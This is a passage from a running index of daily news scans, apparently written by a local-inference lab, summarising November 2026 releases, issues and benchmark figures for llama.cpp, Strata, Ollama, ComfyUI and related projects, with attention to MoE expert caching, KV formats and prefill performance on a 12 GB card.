over-allocate - the same lever that is **1.2 tok/s at `-ub 2048` and 54.5 at `-ub 512`** on our Inkling row.
**[HFR] the Gyro pack moved a third day with every weight byte identical** (`abef06b8e0` &rarr; `dc9e8a5702`,
412.37 GB, card-only commits), the unsloth Inkling tree carries a **402 MB `dspark` drafter** we never staged, and
an HN headline (**503 points**) publishes the **quantisation-quality curve on our model**: **8.87 GB at 2.72 bpp =
99.2 % of teacher, 5.38 GB at 1.65 bpp = 89.0 %** - MLX-only, but exactly the instrument our 30/30 battery lacks.
**[ARX] did not advance** (third read of the 20 November batch). **[RD] 403** on both JSON hosts with the
189,908-B page, so two 3060 12 GB posts are title-only.

**2026-11-21 &middot; [Daily news scan: the expert-cache hit rate is the quantity that moved, Ollama's stable release was a rename, and the 0.2.17 RAM rule gets numbers](NEWS-2026-11-21.md)**

A **24.0 h** window (2026-11-20T14:30Z &rarr; 11-21T14:30Z), the scheduled 06:30 run, with **34.64 GiB free
physical**, **35.68 GiB of commit** and the image track's ComfyUI server back on `8006`. One item dominates because
it lands **inside the bump target**: **`#6478`** reports that on **two 11 GB Turing cards**, with the same config,
pack and prompts and only the `exe` swapped, **expert-cache hit rate falls 96.8 % &rarr; 70.2 % &rarr; 64.6 %** and
decode **62.9 &rarr; 40.3 &rarr; 35.3 tok/s** across engines **0.1.52 / 0.1.62 / 0.1.63**, with **0.1.53 clean**
(95.8-97.4 %) - a **0.1.54-0.1.61** regression window - and **every** single-variable arm inside 0.1.63 inert except
**`STRATA_ROUTE_TAIL_SKIP=7`**, which recovers **41.5 tok/s and 72.0 %**, i.e. **~8 of ~22 tok/s**. The thread's
companion (**`#6488`**) prices the same switch from the other side: **+22 % mean, +56 % on a warm prefix, cold
request flat**, with the engine's own log showing **hit 87.8 &rarr; 95.4 %** and PCIe expert reads **13.2 &rarr;
7.7 %** - and names `#5225`'s tool-call corruption as what the flip buys. **So sections 1, 2 and 7 are one
variable, and a slot count is not a cache**: the 11-01 resident ladder and the 11-16 cache ladder both varied slots
as if the hit rate were a pack property, and every Strata row we hold is 0.1.47. The 11-20 file's **RAM-17** rule
now has numbers - **64 GB: 40 &rarr; 47 GiB of experts, 97.7 &rarr; 37.0 GB of SSD read, 57.7 &rarr; 84.2 tok/s**,
at **9.3 GiB free** against this lab's **9 GiB floor**, and an explicit **`--resident-budget-gib` neutralises it**
(`#6435`, reproduced twice, plus the engine log line naming 15.40 vs 18.3 GiB). **`#6489`** puts a **-21 % 16K cold
prefill** step between 0.1.55 and 0.1.60 that **no switch moves**, with a second reporter whose sign is the
**opposite** on a layer split. **`#6503`** shows 0.1.63 turning on **four `sm_120` switches by default** (`HC_UPMIX
L2_PF Q80_ROWS1 EXP_MODE` - 0.1.62 printed no such line) under which one pack returns **garbled token soup** while
`UD-Q4_K_XL` is clean. **`#6498`** is the first standard-protocol **`Q2_0` on 12 GB at 0.1.63**: **1,160 tok/s
prefill / 42.8 decode at 260,050 real tokens**, 2/2 recall, drafting off - **1.8x** our own 815.6. Elsewhere:
**Ollama `v0.40.17` went stable by rewriting the release object** (`created_at` 11-21, `published_at` 11-10, `-rc2`
gone - the **sixth dating trap**) and it ships the **iGPU pinned-memory and Windows iGPU KV fixes** plus the
closure of **`#18531`**. **llama.cpp** ran **38 commits / 38 merged PRs / 16 tags** to **`b12606`**, and the one on
our path is **`#30846`**, which changes the **memory access pattern of the CPU dense matmul every `--cpu-moe` arm
runs through** (**+14.3 % at 16 threads**, "provided memory bandwidth is not a bottleneck"). **ComfyUI** still has
no release, **`v0.46.2` and `v0.46.3` both 404** while their backport PRs exist, and **`#17902`** prices the
cast-buffer defect at **1,920 MiB x 2 offload streams** out of resident weights. Adjacent: **FreeToken `#938`**
sizes a CPU MoE pool to **visible** cores instead of a **cgroup quota** and loses **5x** (**31.2/34.5 &rarr;
158.2/180.9 tok/s** on our model shape), the same cgroup class Strata fixed twice in 0.2.17; **exllamav3 `#602`**
splits the **embedded MTP head** to CPU with the target's experts; **flashinfer `#8831`** makes MoE output depend on
**batch size below 74 tokens**. **[HFR] the Gyro pack moved 11 minutes after the last scan closed with every size
identical** (`8efdc41d09` &rarr; `abef06b8e0`, commit "Update README.md", 412.37 GB, 13 files) - and a mirror,
**`nokkela-ai/Qwen3.8-Flash-Next-GSQ-RCO-GGUF`**, publishes **per-quant quality plots for our exact pack family**.
**[ARX] did not advance** (weekend; both listings still Friday 20 November). **[RD] 403**, 25th failure in 28 days.

**2026-11-20 &middot; [Daily news scan: Strata ships 0.2.17 and turns off three of its own defaults, llama.cpp closes the crash we voided yesterday, and Microsoft puts RDMA over USB4 in front of local models on Windows](NEWS-2026-11-20.md)**

A **24.0 h** window (2026-11-19T14:30Z &rarr; 11-20T14:30Z), the scheduled 06:30 run, on the loosest gates in a
week (**39.34 GiB free physical**, **43.59 GiB of commit**, and the image track's ComfyUI server gone from
`8006`). **Strata `v0.2.17`** (2026-11-20T08:24:35Z, 34 assets, feed **sequence 129**) moves the bump target a
**third time in four scans** to **app 0.2.17 / engine 0.1.63 / Control 0.1.63** - Windows CUDA 13 asset
**487,577,860 B**, **+124,959 B** on 0.1.62, build **`01d81206d420+cuda13.0`**, `sm_120` still present - and the
substance is that **three defaults our arms depended on turned off**. `STRATA_ROUTE_TAIL_SKIP` is now **Off**
(the 11-16 declaration becomes a readback; it costs a 12 GB-class card **39.2 &rarr; 35.5 tok/s**),
**`--short-read` moved 64 &rarr; 16 on cc 12.0 and the vendor's identity gate names our card as its exception**
(RTX 5070 **8 of 10** prompts identical at the default against **10 of 10** with **`--short-read 64`**), and
**`STRATA_ADAPT_FETCH=2`** is on for cc 12.x cards of 16 GB or less **but only in arena mode, not in the
`--resident-budget-gib` mode our arms run**. The RAM-17 rule names UD-Q4_K_XL/UD-IQ4_XS only, so **`q2_0` is
exempt**. Two of our own rules retire at 0.1.63 and not before: **the `--expert-cache` two-chunk abort is fixed**
(`#6134`, `#5104`, `#5354`, `#6018`, `#5966`) and **Q4_K down experts now load** (`#5595`). The day's sharpest
item is one we cannot test: **`#6406`** unlocks the wide DFlash2 window for **+89 % decode**, and its limits
clause **names our card as excluded** ("cards under 15 GB, such as **RTX 5070 12 GB**"). **`#6403`** prices the
chunk lever on exactly 12 GB (auto picks **7,936** where 8,192 fits; 16K prompt read **2,991 &rarr; 3,474**), and
**`#6380`** bisects the append re-read into the **host layer** - **0 reused on a single GPU since 0.2.11**,
two-GPU layer split unaffected - which means a row reporting near-zero `reused` may be measuring a cache that is
never consulted. **llama.cpp**: 34 commits and **`b12569`** is the first tag carrying **`#32636`** (the fix for
the MoE-cache crash we voided on 11-19 - **a graph-node budget, 3,777 tensors against 3,544**), **`#31345`**
(IQ1_M `MUL_MAT_ID` precision, **inf &rarr; finite**) and **`#32505`**. Adjacent: **vLLM `#68964`** hangs a
**GDN hybrid** on Windows/WDDM with the main thread inside a CUDA driver call at **100 % util / 1-2 % memory
bandwidth** - the `basalt #261` class in a second engine. And **[HN] Microsoft's RDMA over USB4** developer
preview runs **one model across PCs** over NetworkDirect at **28-50 µs** round trip, with partner rows
(**Qwen3-235B-A22B, 21.98 tok/s** on three Ryzen AI Max boxes; **GPT-OSS-120B 49.4-54.2 tok/s** on three to four
Core Ultras) - **not testable here**: one PC, no Insider build, and it needs **test signing with Secure Boot
off**.

**2026-11-19 &middot; [Daily news scan: Strata ships an engine with no ggml and no llama.cpp kernels, it loses 10-20 % of decode on two cards and 4-6x of prefill on one, and ComfyUI hands us both image-determinism fixes in one release](NEWS-2026-11-19.md)**

A **24.0 h** window (2026-11-18T14:30Z &rarr; 11-19T14:30Z), the scheduled 06:30 run. **Strata `v0.2.16`** (2026-11-18T21:57:34Z, 37 assets, feed **sequence 128**) moves the bump target to **app 0.2.16 / engine 0.1.62 / Control 0.1.62** and says what it is in one sentence: *"The engines for NVIDIA, AMD, Intel Arc and the Mac run on Strata's own code, with no ggml and no llama.cpp matrix kernels."* The Windows CUDA 13 asset is **487,452,901 B against 577,971,407 at 0.1.60 (-15.7 %)**. The vendor's own identity gate then **names our card and excludes it**: the Windows CUDA 12 engine on an **RTX 5070** differs on **2 of 10** prompts *"because it now has native code for that card"*. Two independent regressions arrive with it - **`#6279`**: RTX 4090 Windows, `standard-v1` decode **81.6 / 78.0 / 87.8 &rarr; 72 / 73 / 69-75** with prompt flat; **`#6208`** gains its **first outside reproduction on an RTX 4070**, 0.2.13.1 **50-100 tok/s** and ~**1,500** experts in VRAM against 0.2.16 **40-75** and ~**1,400**. **`#6248`** reports **4-6x slower prefill** on RAM-offloaded MoE (58.5k: **~25.5 s &rarr; 162 s**) and a second box with the same shape **does not reproduce it** (144.5k: **49.0-49.4 s &rarr; 45.2-45.3 s**), with the `--expert-profile` battery the declared difference. **`#6249`** is the first real mechanism for the append cost (**~2.9 s per over-chunk read**, fixed by keeping a short last chunk); **`#6273`** measures the per-KV-format context ceiling on 16 GB (`int8` refuses to grow at 512K, `q4_0` holds it for **-13 %** decode). **DeepSeek is removed from 0.2.14 onward** and the maintainer said so today - with the removal living in the **app/Control** layer, not the engine, so an engine rollback restores nothing. **ComfyUI v0.46.0** carries **both** determinism fixes this lab was holding (`#17741` APG at cfg 1.0, `#16491` the dynamic-VRAM schedule leak). **llama.cpp** merges 32 PRs and one is aimed at our model's CPU-side n-gram table (`#32514`, **1.23 &rarr; 0.21 ms**), with first tags computed by `compare`: **`#32514` &le; `b12521`, `#30672` `b12527`, `#31913` `b12529`, `#32545` `b12540`** - and `#31913` finally fixes a bug whose issue had been **closed as 'completed' without a fix**. A first-party HF post independently reproduces our bandwidth constants on 32 GB (dense traffic **5.4 &rarr; 3.9 GB/token**, prefill **68 &rarr; ~228 tok/s**) and concludes *"Transformers didn't beat Strata"*.

**2026-11-18 &middot; [Daily news scan: someone with our exact card benchmarks the ternary pack at 43 tok/s, the display-move is finally measured on 12 GB, and both fixes for the append re-read are dead](NEWS-2026-11-18.md)**

A **24.0 h** window (2026-11-17T14:30Z &rarr; 11-18T14:30Z), the scheduled 06:30 run. The headline is a correction: **`#6181`** plus the community report inside it runs **Gyro-S `TQ1_0`** on an **RTX 5070 12 GB, Windows 11 26200** with Strata **0.1.59 release binaries** at **43 tok/s decode** (short/4K/16K medians 43.3 / 44.0 / 42.5), **805-1,327 tok/s prompt** at 4K/16K, **52.7-58.6 with DFlash2**, **8/8 recall** on 30K and 60K, and a **319-request soak with 0 failures** - with **19.6 GiB of experts locked in RAM** and **4,503 of 24,576 experts (4.40 GiB)** in VRAM. The same PR's section 3 is the experiment this lab has had gated since October: desktop on the **RTX 5070** reads **33-41 / 42-48 tok/s** and **~1,170** prompt at 30K, desktop on the **Radeon 780M** reads **46-49 / 57** and **~1,370** - **+19-36 % decode and +17 % prompt**, and it reconciles with `#5874`'s "iGPU enabled but display not moved breaks the start". Two more defaults turn out to change behaviour: **`STRATA_WINDOW_WARM`** with `ROUTE_PRIOR` (first-request P(`<|im_end|>`) **4.8-7.4 %** against **1.0 %** on 0.2.13.1, **10 of 137** answers short against **0 of 48**; `=0` restores 1.7 %), and **`STRATA_OWN_CPU_QUANT`**, ON by default, 4 % slower on the K-quants and **20-22 %** on `q8_0`/`q4_0` while activations win 4.3x. **`#6208`** finds the 0.2.15 12 GB cache collapse (**34.0 against 55.6 tok/s**, static resident set **25-42 %** against **72-81 %**) and `STRATA_ADAPT_FETCH=1` as the only remedy. On the append re-read, **both surviving candidates die**: `--prompt-cache-tail` is live and inert (**123,648 reused / 11,797 re-read** identical across ten reps) and `STRATA_PLE_AUTO_RAM=0` pays with `pinned 0.00 GiB` and a `page-locking refused` fallback. llama.cpp merged **36 PRs / 24 tags**, including **few-row MMQ for `MUL_MAT_ID`** (first tag **`b12478`**) and **`LLAMA_MOE_RANDOM_ROUTING=1`** (in no tag yet); a bisect names **`#30449`** for a Windows ROCm large-MoE crash whose fix keeps the 4 GiB limit for CUDA; and an adjacent Windows report has page-locked RAM survive `kill` and need a power cycle. Shortlist: **four edits, one build decision, two gated downloads**.

**2026-11-17 &middot; [Daily news scan: engine 0.1.60 re-reads a whole chunk on every appended agent turn, and the disagreement in the previous day's Strata prompt numbers is the cap the engine chooses for itself](NEWS-2026-11-17.md)**

A **24.0 h** window (2026-11-16T14:30Z &rarr; 11-17T14:30Z), the scheduled 06:30 run. Strata filed **`#6136`**, and it lands on the workload this lab actually runs: engine **0.1.60** re-reads an entire chunk when a few tokens are appended - `prefix + 9-token tail` reads **810-853 ms on 0.1.54 against 5,276-5,296 ms on 0.1.60 (6.4x slower)**, while the *identical* resend got **17x faster** and the first read **+7.5 %**. The cause is one line, `per = tokens / n + (tokens % n != 0)` in `equal_cut_rule.hpp`, which moves every chunk boundary when the token count changes, and their log shows the consequence exactly: **`50223 reused + 16754 read`**, and 16,754 is 66,977/4. `STRATA_PREFILL_EQUAL=0` cuts it to 1,697 tokens; adding `STRATA_PREFILL_CPU_SHARE=0` to 161 - still **+79 %**, on a fixed 1.5 s resume. `#6074`'s thread then supplied the missing control: the same card **auto-caps at 17,664 on 0.1.59 and 17,920 on 0.1.60**, so a fixed prompt length is two different workloads and the -13 %/+48 % spread is not a contradiction. **`#6128` flips the sign of our own reserve result** (on 0.1.60, reserve 700 lets the cache finish above its auto estimate and decode **0.2-42 tok/s**; 1,500 is fine), and **`#6134`/`#6130`** put two correctness rules on the native path - a 256-expert pack cannot prefill, and an RX 7900 read "STRATA 412" for "STRATA 42". llama.cpp reached **`b12475`** with 34 commits, notably **`#28111`** - IQ-quant `mul_mat` is **not batch-invariant at n = 5 and n = 8 on SM120**, our card and a drafter's verify window, with three independent reproductions. ComfyUI has **five tags and five 404s** plus **`#16491`**, a merged fix for dynamic VRAM restoring a model's sampling schedule into the next model (ABA renders at a fixed seed). Hugging Face turned up the most-downloaded pack of our own family, **`agentionai/...-Gyro-GGUF`** (**1.99 M** downloads, ternary **`TQ2_0`/`TQ1_0`/`TQ3_0`**, licence `other`), with **`-noPLE`** variants at **37 GB against 91** - the `--ple` question answered by shipping the table off. arXiv advanced to **Tuesday 17 November** (160 new cs.CL of 353, 252 of 774), and **`2611.20119` CECAR** is the published form of our own routing-prior cost. Reddit 403/302 for the nineteenth failure in twenty-two days.

**2026-11-16 &middot; [Daily news scan: Strata replaces llama.cpp's prompt kernels and the result splits by card, and a 12 GB viewer shows the CPU share's sign flips with the load mode](NEWS-2026-11-16.md)**

A **24.0 h** window (2026-11-15T14:30Z &rarr; 11-16T14:30Z), the scheduled 06:30 run. **Strata shipped twice**: `v0.2.14` (11-15T18:08:50Z) moves the prompt path onto **its own kernels** with **engine 0.1.60** (`-DSTRATA_MMQ=ON` keeps the llama.cpp path; the Windows CUDA 13 engine drops **630,783,433 &rarr; 577,971,407 B**), and `v0.2.15` (11-16T09:22:29Z) ships **Control 0.1.61** and leaves every engine at 0.1.60 - so the bump target is now **app 0.2.15 / engine 0.1.60 / Control 0.1.61**. The evidence splits by card: against 0.2.13 the vendor reads **+28 % to +48 %** on 4090/5090/5070 Ti, while against its own llama.cpp-kernel build it reads **-3 to -10 % (Titan RTX), -10 to -11 % (P100), -9 to -18 % (2x A4000), -28 % at 2K (R9700)** - and **`#6074` measures an sm_120 16 GB 5080 at -13.0 % at 20,000 tokens** (ranges non-overlapping, drift control +0.2 %/-1.8 %), with the **trailing chunk** as the one separating variable. `#6053`/`#6088` (6x V100) and `#6067` (RX 7900, -40 %) agree on the loss; `#6091` (2x 4090) reads **+28.2 %**. **Our 12 GB card is in the vendor's "not measured against 0.2.13" list**, so the bump is an A/B, not a version claim. Also: **`#5136`** - `STRATA_ROUTE_TAIL_SKIP` is **on by default at rank 7 on CUDA** and changes answers in a way that **keys on live cache residency**; **`#32401`** - an all-zero sub-block makes `quantize_row_iq3_s_impl` write one slot early for the rest of the block (error **2.019 &rarr; 0.124** with a two-line fix); **`#26348`** - a VNNI Q2_0 dot at **3.0-3.6x** on CPU, with a **KLD 0.000310** cost from GCC's FMA contraction; **`#32375`** - Pascal **0/6 facts on GPU against 6/6 on CPU, same binary**. Ollama merged the Windows iGPU pinned-memory fix (**`#19636`**); ComfyUI has **four tags and zero release objects**; Colibri filed **`#2869`**, a Windows KV-slot hang that never releases a disconnected request. **arXiv advanced for the first time since 11-13** (Monday 16 November, 37 new cs.CL, 78 new cs.LG), and the paper to keep is **`2611.17605`**: at **3 GB listed, the "larger model at lower precision" rule does not pay**. **[YT]** one in-window upload on a **12 GB card** shows the CPU share's sign flipping with **`--load-mode none`** (+52 % under mmap, worse than share 0 when resident), and **FP8 KV** refused on that family. Reddit blocked for the **eighteenth** time in twenty-one days.

**2026-11-15 &middot; [Daily news scan: the fix the last file was watching reached a tag eight minutes after it closed, a CUDA kernel we never recorded re-prices our MTP row, and ComfyUI's cast-buffer leak is a pin rather than a size](NEWS-2026-11-15.md)**

A **23.9 h** window (2026-11-14T14:35Z &rarr; 11-15T14:30Z), the scheduled 06:30 run. **`b12383`, published 2026-11-14T14:43:25Z, is the first tag containing `#31775`** (`compare/c56be864f...b12383` &rarr; behind 0, and no `b12382` exists), eight minutes after the previous file said the next tag would be the first that can - so the build gate is now **`>= b12383`** and `-nkvo` + `--moe-cache-mib` is legal from it. **`#31533` ("CUDA: few-row MMQ for BS 2-24", merged 11-12T13:12:46Z, `0fb8f1577`) is in `>= b12359` and not in `b12208`**, and a properly interleaved 3090 benchmark reads **MTP +52 % / +55 % on v1.0.0 against +11 % / +17 % on pre-v1, with draft acceptance unchanged at 32-33 %** - so the **-7.3 % wall tax our own MTP row measured on b11461 was the verify step**, not the drafter. The lazy-KV PR that "would end KV-before-experts" (`#32170`) **closed unmerged** on doctrine: *"this deviates from the project's core concept - which is to allocate a fixed amount of memory once."* Strata's busiest window without a release (100 items) contains **`#6018`**, a 12 GB cc 12.0 Windows card crashing on the **second prefill chunk** when `--prefill auto` picked 4864 tokens (second witness that auto chunks break), and **`#6020`**, where `STRATA_PREFILL_RING` auto chose 96 against a manual 512 worth **+23-24 % prefill**, over three interleaved rounds. ComfyUI **`#17122`/`#17123`** corrects our reading of the cast buffer: since `#14372` `reset_cast_buffers()` runs only on the aimdo path, so one **15 MB** weight pins **~13 GB** of an encoder's mmap through `LARGEST_CASTED_WEIGHT` and the job stalls at 3 % GPU - with the fix accepted on **pixel-identical output**. Ollama has **0 commits** and `#19519` names our own `.wslconfig memory=8GB` as a GPU cap inside WSL2. Maya **`#995`** measures the opposite of our Windows file-cache finding, reconciled by whether the pack fits in RAM - and this box is the boundary. arXiv frozen a third day (626 / 1,521), so `2611.12634` and `2611.11079` were read: **batch-invariant kernels cost 0.55x throughput and reduction order imposes a 0.17-0.22 nat floor**, and **task-informed calibration is worth +1.83 pp at two bits**. Reddit 403 again. Seven shortlisted items, six of them edits.

**2026-11-14 (b) &middot; [Daily news scan: the MoE cache aborts at load on our model family, and its fix merged without a tag; ComfyUI's silent conditioning corruption is deterministic in every memory mode](NEWS-2026-11-14b.md)**

A **4.9 h** window (2026-11-14T09:40Z &rarr; 14:35Z), written as **`b`** because the morning scan was hand-written before the scheduled 06:30 task's own start line existed. llama.cpp `#31675`/`#31775`: `--moe-cache-mib` with **`-nkvo`** on a **hybrid MoE** model aborts during the warmup decode, scheduler-caused, verified on **CUDA** on both of our model families; the fix **merged 14:14:49Z** and **no published tag carries it**, since `b12381` is behind the merge commit while master is 3 ahead. Our own ladder never declared `-nkvo`, so no row is invalidated - the rule added is VOID-before-start. ComfyUI `#17187` is an instrument gap: a conditioning corruption reported **bit-identical across default, `--disable-dynamic-vram` and `--disable-pinned-memory`**, which passes both our free-VRAM floor and our same-seed byte check. Strata `#5943` is the mirror of our lend-region result at **-26 % decode**; `#5942` kills the engine on a standalone `--ple-gguf` table and then drops the flag silently. Colibri `#2831` corrected itself and the correction lands on **Q4_K = 2.1x** where IQ4_XS is 1.1x. Ollama did not move; arXiv did not advance; HN had 150 stories and none on axis; Reddit blocked again.

**2026-11-14 &middot; [Daily news scan: a thin Saturday, one post-release regression on a card we do not have, and three pack revisions that predate the window](NEWS-2026-11-14.md)**

A 19.2 h weekend window. llama.cpp's `v1.0.0` was already reported by the 11-13 file, so what is new is its first regression (`#32245`, V100 prefill, sm_70 only) and the fact that the fused KV dequant now names `f8_e4m3`. Strata's `#5939` loses a V100 on Windows with the current engine 0.1.59; ComfyUI's `#16225` fails a VBAR allocation on a 50-series laptop, which is our image configuration; Ollama's VRAM-accounting fix is still a PR. Three pack revisions predate the window and are older than our staged copy. arXiv did not advance; Reddit is blocked for the fifteenth time in eighteen days.

**2026-11-13 &middot; [Daily news scan: llama.cpp ships v1.0.0 with every lever this lab has been shortlisting, and a quantisation-comparison noise floor is published that is larger than the effect we have been chasing](NEWS-2026-11-13.md)**
&ndash; a **24.0 h** window (2026-11-12T14:30Z &rarr; 2026-11-13T14:30Z). **llama.cpp published `v1.0.0` at
2026-11-13T10:20:19Z, and `compare/b12359...v1.0.0` is `identical`, so the release's tree *is* nightly `b12359`** (b12318
is **ahead 41**; nightly b12360, published 18 minutes earlier, is **behind by 1**). One asset - `nightly-tag.txt`, 7 bytes -
so a download is still a rolling tag, but the tree now carries **OCP FP8 KV** (`-ctk/-ctv f8_e4m3`), **the MoE cache with a
CPU share and LRFU/ClassLRU**, **external PLE/engram shards** (`--ple`/`--shard`) and **the Windows unbuffered load** in one
stable release, plus ggml v1.0.0; the prune removes **35 deprecated functions, `llama_set_warmup` and `--defrag-thold`**.
**A published noise floor reframes our decision metric**: `2611.15671` measures every non-quantisation source on 2,400
public decisions (**0-0.92 %**, with one stack's restarts **bit-identical on every record**, vLLM restarts flipping 0/5/20,
an engine change 6-16, a batch-size change 8-15) and sets Q4_K_M at **5.79 % / 3.50 %**, NVFP4 at **5.79 % / 5.67 %** -
**every 4-bit interval excludes every non-quantisation source** - while **accuracy hides it**: Clef's Q4_K_M moves accuracy
by a **net six questions (-0.02 points)** as **436 decisions get worse**. **Strata `#5876` shows KV is reserved before
expert placement**: at `--max-context 98304` an 11 GB card places **18 of 256** experts per layer against **116 of 256** at
32,768, so a large window costs **6x the resident experts with no warning** - and our arms declare 65,536. **`#5874` puts a
prerequisite on the gated display change**: enabling the iGPU (monitors still on the NVIDIA card) makes the VRAM probe read
**0 GiB** and refuses every start **4/4** on 0.2.13 / 0.1.59. `#5919` shows the GUI delivering `--kv int8` from a `q4_0`
selection on that same bump target, `#5890` shows `draft_n` reading **0** while the batch path drafts **69.6 %**, `#5880`
adds a **fifth** slowness report (**-12-15 %** on 0.1.57/0.1.59, with **7,623 against 7,886 cache slots** as the mechanism),
and `#5894` bounds the DSV4.1 route at **224.8 tok/s prefill where 0.1.49.2 read 2,220.6**. Ollama's fix for yesterday's
headline is a **32-line PR that is `blocked`**. ComfyUI's **RAM pressure cache evicts a running workflow's models** and
reloads from disk, keyed on **free RAM** - a covariate the image track has never declared - and its APG node changes the
result at **cfg 1.0**, the setting every staged image arm uses. [HFR] our reference pack's README now documents
**swapping the Engram table for a llama.cpp `--ple` shard** (revision moved, **1,863,300,417,477 B** unchanged). [ARX]
**advanced**: cs.CL **237 / 86 new**, cs.LG **611 / 186 new**. [RD] 403, eighteenth failure in nineteen days. [HN] the 1.0
drew **4 + 4 points** across two submissions. No engine started, `ai_bench` untouched, WSL shut down and verified.

**2026-11-12 &middot; [Daily news scan: ComfyUI's 12 GB Dynamic-VRAM failure is three separate bugs with bit-identical fixes, a per-card table shows a small MoE cache slower than no cache at all, and llama.cpp's idle weights leave VRAM when commit headroom exists](NEWS-2026-11-12.md)**
&ndash; a **24.0 h** window (2026-11-11T14:30Z &rarr; 2026-11-12T14:30Z). **ComfyUI filed four issues in one minute on one
12 GB card - v0.45.0 + aimdo 0.6.0, FastH3 at 109k video tokens - and each fix is measured bit-identical**: the MLP
materialises every token at once (a **6.3 GB** bf16 `fc1` buffer against **0.9 GB** chunked, *"max diff 0.0"*), the
malloc graph keeps its VRAM between sampling steps so step 2 OOMs with **~28 MB free** while torch held under 700 MB, and
the VSA RoPE cache keys on a `weakref` that never matches. **`#17704` is the same subsystem silently dropping a LoRA
patch: 0.000 mean pixel difference and 0.00 % of pixels against 47.8 and 99.98 % with Dynamic VRAM off.**
**A per-card table now says a small MoE cache is slower than no cache at all**: a 5060 Ti reads **18.7 tok/s** where it
read **44** with no cache, a 2080 Ti **23.5** where it read **42**, and the CPU share recovers both - and the claim that
**Ollama never passes the flag** is true in source (`llm/llama_server.go` at `main` has no `moe-cache` string), so every
Ollama row we hold is a **no-cache** row. **llama.cpp `#32124` shows Windows evicting ~30 GiB of idle device-local
weights to ~0.1 GiB *"within one sample"* when commit headroom exists** (TTFT 35-50 s against 22 s), with an AMD KMD D3
root cause and an Intel witness. **Strata `#5104` supplies the control our chunk rule already followed**: `--prefill auto`
aborts on every prompt over ~2,300 tokens on a Windows **build 26300** box at engine 0.1.58, while six fixed chunks from
1024 to 4096 abort zero times; and **`#5852` measures our pack's KV on our engine line** - Q2_0 at `--kv int8` is
**12.4 KiB/token** (**0.77 GiB at our 65,536**), `q4_0` is 6.9, and `--kv-resident` is the flag that decides how much of
the session sits in VRAM (1,147 &rarr; 7,302 slots, 76.7 &rarr; 93.8 tok/s). **Ollama `#19457` traces a context shift
that re-applies the YaRN amplitude to already-roped keys**, multiplying the cache per shift (MATH-500 4/160 &rarr;
38/160); **`#19670`** is the fifth engine whose own memory prediction is wrong. **[HN] Huawei's MACaQ** (124 points,
Apache-2.0, arXiv 2611.10649) ships a llama.cpp backend and a `MACaQ-R` mode that refines an existing GGUF - and names
`FLUX.2-klein-4B`, our image arm's checkpoint. [HFR] our reference pack moved to a **third conversion of the same source**
with a 0.25 MiB size change no size or `.src_sha` check can see; `clef` arrived at **Q4_K_M 16.59 GB**. [ARX] did not
advance - third count of the same batch. [RD] 403, seventeenth failure in eighteen days. No engine started, `ai_bench`
untouched, WSL shut down and verified.

**2026-11-11 &middot; [Daily news scan: llama.cpp merges an FP8 KV cache and deletes the GDN knobs, ComfyUI's host-buffer staging takes a second NVMe off the Windows bus, and Ollama's VRAM-accounting fix is closed without merging](NEWS-2026-11-11.md)**
&ndash; a **24.0 h** window (2026-11-10T14:30Z &rarr; 2026-11-11T14:30Z). **llama.cpp merged `#28392` "Add FP8 KV-cache
support" (+710/-25) at 2026-11-10T16:08:33Z, and `b12274` is the first tag carrying it** - `compare/202c1a22...b12273` is
**behind 1**, `...b12274` is **identical**. Its scales are graph-level, its tests include **context shifts** (where
`#30541`'s quantised-KV restore bug lived), and `#28413` CUDA OCP FP8 merged the next morning. `#32078` (+13/-510) then
deleted the non-fused GDN path and the **ubatch-dependent graph budget**, closing our never-tested `#31987` eleven minutes
later - so graph topology is independent of `-ub` again, and a build below it can have a different graph at a different
`-ub`. **ComfyUI `#17677` and a datapoint in its 79-comment `#15255` describe the same failure from two reporters: the
aimdo host-buffer path's parallel `read_file_to_device` takes a second NVMe off the Windows bus** (`GetOverlappedResult
error=433`, then `hostbuf_file_reader_read failed`, drive gone until reboot), reproduced across a reformatted drive, a
different M.2 slot and a different NVMe, and fixed by `--disable-dynamic-vram --disable-pinned-memory` at **25-35 %**
wall - the second engine in two weeks with an NVMe dropping out under inference, after Strata `#5397`. **Ollama `#19609`,
the accurate VRAM prediction for hybrid models and quantised KV, was closed unmerged with 0 comments** at
2026-11-11T13:39:38Z, the second memory-accounting fix closed without merging in two days. **Strata `#3354` explains our
`drafts accepted 0 of 0`**: the model card's `presence_penalty 1.5` reaches `temperature: 0` requests and the q36 engine
drafts only when `needs_logits()` is false, so every Strata arm must declare its sampling block. **[ARX] prefix-cached
agent serving is metastable** (`2611.13412`): a few minutes of extra arrivals leave a vLLM server at a ~10 % hit ratio and
half throughput for seventy minutes, **throttling admissions recovered 1 of 7 collapsed runs while suspending admitted
sessions recovered all**, and a CPU offload tier only delays it. **[YT] one in-window upload** names the precondition
nobody else does: `--moe-cache-cpu-share` is inert *"until every slot in a section of the cache holds an expert"*. [RD] 403
on all three endpoints, sixteenth failure in seventeen days; [HFR] all five tracked packs unchanged. No engine started,
`ai_bench` untouched, WSL shut down and verified.

**2026-11-10 &middot; [Daily news scan: llama.cpp merges a Windows unbuffered load path and a separate PLE shard, the CPU share that is on by default makes Strata output non-reproducible, and a cache-tuning fix was closed unmerged](NEWS-2026-11-10.md)**
&ndash; a **24.0 h** window (2026-11-09T14:30Z &rarr; 2026-11-10T14:30Z). **llama.cpp merged `#26014` "Windows unbuffered
model load" (+504/-35) at 2026-11-09T18:22:09Z and `#31185` "external PLE file loading" (+313/-93) at 18:41:02Z, and tag
`b12233` is the first carrying both** - `compare/b12230...b12233` is **exactly three commits** (`#31027`, `#26014`,
`#31185`). The Windows PR's 1-3 &rarr; >9 GB/s figure is the **Linux DirectIO** number on the author's PCIe 5.0 NVMe and
it asks for testers, so **the Windows speed is unmeasured**; the PLE PR adds `--shard` / `--ple` and PLE-only conversion
for **Gemma4, Qwen3.8Next, GLM5.3Flash**, which is the separate home for the **28.8 GB** lookup table 0.2.13's fit label
stopped counting. `#30542` (VMM pool reserved a fixed 32 GB of VA and died with three pools) merged next day, and
`#31957`'s two lines close `#31943`'s **2.7x pp512** inert knob. **Strata `#5626` says the prompt-path CPU share is ON by
default on one CUDA card** and both of its parameters come from per-process CUDA-event timings - `STRATA_DBG_CPU_GATE=1`
shows **23 vs 36 of 42** layers on one request - so at temperature 0 the same request differs between engine processes
unless the share is fixed; our 0.1.47 rows were all taken with `auto`. **`ollama #19636` puts the WDDM rule in a fourth
engine with a table**: the shared budget is *"about half of RAM: 63.6 GB on a 128 GB"*, a 75 GB model goes **62.9 ->
47.2 GB** with `--no-host`, and pageable host weights cost **-43 % pp512 at `-ngl 0`** with decode unchanged. `v0.40.16`
